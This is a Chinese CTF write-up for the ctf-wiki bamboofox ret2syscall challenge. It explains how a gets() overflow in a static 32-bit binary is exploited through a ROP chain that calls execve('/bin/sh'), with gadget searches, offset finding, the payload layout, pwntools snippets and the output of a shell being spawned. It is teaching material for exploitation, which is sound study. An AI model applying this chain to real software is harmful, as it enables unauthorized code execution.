# 第 3 题 · ret2syscall

> 题目来源：[ctf-wiki/ctf-challenges · bamboofox-ret2syscall](https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2syscall/bamboofox-ret2syscall)
> 教程：[CTF-Wiki · 基础 ROP · ret2syscall](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/#ret2syscall)
> 纯本地教学，不连接任何真实目标。

## 1. 题目与源码

| 文件 | 说明 |
|---|---|
| `rop.c` | 原题源码（题库提供） |
| `rop` | 原版**静态链接** 32 位二进制（735 KB） |
| `exploit_ret2syscall.py` | 我的脚本（gadget 全部现场搜出来） |
| `reference/exploit.py` | 题库参考答案（地址写死） |

```c
char *shell = "/bin/sh";      // ← 程序里正好有这个字符串

int main(void) {
    char buf[100];
    printf("This time, no system() and NO SHELLCODE!!!\n");
    printf("What do you plan to do?\n");
    gets(buf);                // ← 溢出点
}
```

注意：**程序里没有 `system`，也不允许写 shellcode（NX 开启）**，
但有 `"/bin/sh"` 字符串。所以只能自己拼一个系统调用出来。

## 2. 保护

```
Arch:     i386-32-little
RELRO:    Partial RELRO
Stack:    No canary found
NX:       NX enabled
PIE:      No PIE (0x8048000)
```

静态链接 → 段基址固定、没有 libc 可依赖。

## 3. 原理

32 位 Linux 通过 `int 0x80` 进内核，系统调用号放 `eax`，前三个参数放 `ebx / ecx / edx`。
要拿 shell 就用：

```c
execve("/bin/sh", NULL, NULL);
```

对应寄存器：

| 寄存器 | 值 | 含义 |
|---|---|---|
| eax | `0xb` | execve 的系统调用号 |
| ebx | `0x080be408` | `"/bin/sh"` 的地址 |
| ecx | `0` | argv = NULL |
| edx | `0` | envp = NULL |

我们没法用一条指令同时设好这些寄存器，于是用 gadget（以 `ret` 结尾的短指令序列）一段段拼：

```
[pop eax; ret]        → eax = 0xb
[pop edx; pop ecx; pop ebx; ret] → edx=0, ecx=0, ebx="/bin/sh"
[int 0x80]            → 执行
```

每个 gadget 末尾的 `ret` 会把栈上下一个 4 字节弹进 EIP，这就是 ROP 链能串起来的原因。

## 4. 找 gadget（脚本里是自动搜的）

```bash
ROPgadget --binary rop --only 'pop|ret' | grep -E 'pop eax ; ret$|pop edx ; pop ecx ; pop ebx ; ret'
ROPgadget --binary rop --only 'int'
ROPgadget --binary rop --string '/bin/sh'
```

实测结果：

```
0x080bb196 : pop eax ; ret
0x0806eb90 : pop edx ; pop ecx ; pop ebx ; ret
0x08049421 : int 0x80
0x080be408 : /bin/sh
```

脚本里不写死，用 pwntools 现场搜：

```python
pop_eax         = rop.find_gadget(['pop eax', 'ret']).address
pop_edx_ecx_ebx = rop.find_gadget(['pop edx', 'pop ecx', 'pop ebx', 'ret']).address
int80           = next(a for a in elf.search(b'\xcd\x80') if is_executable(elf, a))
binsh           = next(elf.search(b'/bin/sh'))
```

> `\xcd\x80` 在二进制里出现 12 次，必须挑落在可执行段里的那个（本例是 `0x08049421`），
> 否则会把数据区的字节当成 `int 0x80`。

## 5. 偏移 = 112

```bash
ulimit -c unlimited
cd /tmp && cp /mnt/e/ROP/answer/03-ret2syscall/rop .
python3 -c "
from pwn import *
p = process('./rop'); p.recv(timeout=2)
p.sendline(cyclic(300)); p.wait()"
gdb -nx -q -batch ./rop core -ex 'printf "EIP=%#x\n",$eip'   # EIP=0x62616164
python3 -c "from pwn import cyclic_find; print(cyclic_find(0x62616164))"   # 112
```

## 6. payload 结构（共 140 字节）

```
┌──────────┬───────────────┬──────┬──────────────────────┬───┬───┬──────────┬──────────┐
│ 'A'×112  │ pop_eax;ret   │ 0xb  │ pop_edx;ecx;ebx;ret  │ 0 │ 0 │ binsh    │ int 0x80 │
└──────────┴───────────────┴──────┴──────────────────────┴───┴───┴──────────┴──────────┘
             ↑返回地址         eax     ↑返回地址            edx ecx  ebx
```

## 7. 脚本与运行

```bash
cd answer/03-ret2syscall
python3 exploit_ret2syscall.py
```

实测输出：

```
[+] pop eax;ret            = 0x80bb196
[+] pop edx;ecx;ebx;ret    = 0x806eb90
[+] int 0x80               = 0x8049421
[+] "/bin/sh"              = 0x80be408
[*] payload 长度 = 140
$ id
uid=1000(roya) ...
```

## 8. 坑

1. **`int 0x80` 要挑可执行段里的那个**，`elf.search` 的第一个命中不一定安全，脚本里做了段权限过滤。
2. `flat()` 里写 `0xb` 会按 4 字节打包；如果写成 `b'\x0b'` 就会错位，整条链全废。
3. 静态二进制体积大，`ROP(elf)` 第一次会缓存 gadget，稍慢（本例 85 个）。
4. 教程里 `binsh = 0x80be408` 少写了一位，正确是 `0x080be408`。

## 9. 32 位 / 64 位差异

| | 32 位（本题） | 64 位 |
|---|---|---|
| 触发指令 | `int 0x80` | `syscall` |
| 调用号寄存器 | eax | rax |
| 参数 | ebx/ecx/edx | rdi/rsi/rdx/r10/r8/r9 |
| execve 号 | `0xb` | `0x3b` |
| 常用 gadget | `pop eax; ret`、`pop edx;ecx;ebx;ret` | 通常靠 `__libc_csu_init` 或 `pop rdi; ret` 等 |
